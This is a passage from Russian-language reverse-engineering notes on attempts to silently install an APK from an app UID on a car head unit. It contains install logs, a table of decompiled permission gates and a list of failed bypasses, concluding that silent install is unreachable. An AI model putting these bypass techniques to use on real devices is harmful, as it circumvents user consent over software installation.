(контроль без multi-package) и `multiself` с этим APK. Результат (`selfsingle` 07:45:14, 07:46:52;
`multiself` 07:47:14):

```
handleStreamValidateAndCommit, session ready, begin to verify & install com.avatr.ivi.noticecenter
INSTALL_STATUS status=-1 pkg=null msg=null
START u11 {act=android.content.pm.action.CONFIRM_INSTALL ...} from uid 1110205
PackageInstaller: InstallStartImpl:not allow install unknown apps in X1!
dispatchSessionFinished, return code: -115, msg: User rejected permissions
INSTALL_STATUS status=3 pkg=com.avatr.ivi.noticecenter msg=INSTALL_FAILED_ABORTED: User rejected permissions
versionCode=1 (остался)
```

`multiself` с targetSdk29: тот же «child session … is closed for com.avatr.ivi.noticecenter» →
«No child sessions found!» → `status=1`. Ни одного silent install.

**Почему `status=-1` сохранился даже при targetSdk 29 — оставшиеся гейты хвоста `prepareForVerification()`:**

| Гейт | Код | Состояние |
|---|---|---|
| `computeUserActionRequirement()` может вернуть `1`, если `isSelfUpdate`/`isInstallerOfRecord` не сработали (существующий installer пакета = `com.huawei.appinstaller.car`, а не мы — та же проблема installer-of-record из §15.4 п.4 / §15.7) | `smali:3330-3370,3514-3537` | не исключено |
| `apkLite.getTargetSdk() < 29` → `sendPendingUserActionIntent()` | `java:2446-2449` | снят сборкой self.apk (29) |
| `z==true → SilentUpdatePolicy.isSilentUpdateAllowed()`; при отсутствии провайдера `content://com.huawei.installer.updatepolicy.silentupdate` метод возвращает **false** → `sendPendingUserActionIntent()` | `SilentUpdatePolicy.java:85-124` (строки 108-109), `java:2456-2460` | `dumpsys package` не содержит `silentinstall|installpolicy` → провайдера нет |
| `SilentInstallPolicy` (`content://com.huawei.installer.installpolicy.silentinstall`) + `SilentInstallAuthenticationValidator` | `SilentInstallPolicy.java:71-101`, `java:2462-2463,3390` | для app uid `v11==0` → `isSilentInstallAllowed` пропускается; validator остаётся |
| `mPermissionsManuallyAccepted` (ветка 0 → `return 0`) | `PackageInstallerService.java:1207-1215` | требует `INSTALL_PACKAGES`; `javap` показал, что у `PackageInstaller.Session` НЕТ hidden `setPermissionsResult` (только `commit/isMultiPackage/getChildSessionIds/addChildSessionId/removeChildSessionId`) |
| `installFlags & 32` (INSTALL_FROM_ADB) | `createSessionInternal:475-487` | бит принудительно сбрасывается для uid != 0/2000 |
| `HwAdbManager.setHdbKey()` / `hdbEncode` | §12, эксперимент 2 | закрыто серверным `isApp()`-гейтом |

**Общий вывод направлений A и B (FINAL):** полностью тихая установка APK из app uid без ПК после
ребутa на этом user-билде **структурно недостижима**. Все обходы (`computeUserActionRequirement()==0/2`,
`mPermissionsManuallyAccepted`, DO/affiliated PO, `INSTALL_FROM_ADB`, HDB-ключ, installer-of-record,
multi-package, self-update с targetSdk 29) упираются в один и тот же привилегированный барьер:
`INSTALL_PACKAGES` / Device Owner / system_server / подпись системного installer'а. Рабочим остаётся
только путь с **одним нажатием** (§13.2) либо повторное включение ADB с ПК (§14.6).

**Артефакты §15.8–15.9:** `NoticecenterProvider.java` (`multitest`, `multiself`, `selfsingle`,
исправленный комментарий `multiPackageTest`, починка `tailMarker()`), `AndroidManifest.self.xml`,
`build_self.bat`, `build_self/self.apk`, `/data/local/tmp/harmony-autostart/self.apk`,
`device_pull/smali_c2/.../PackageInstallerSession.smali` (`:3082,12717,19390,19860,20495,20837,23087`),
`jadx_out/services/sources/com/android/server/pm/PackageInstallerSession.java` (`:877,2407-2480`),
`PackageInstallerService.java` (`:441-510,1207-1215`), `HwAdbManager.java`,
`SilentUpdatePolicy.java`, `SilentInstallPolicy.java`.

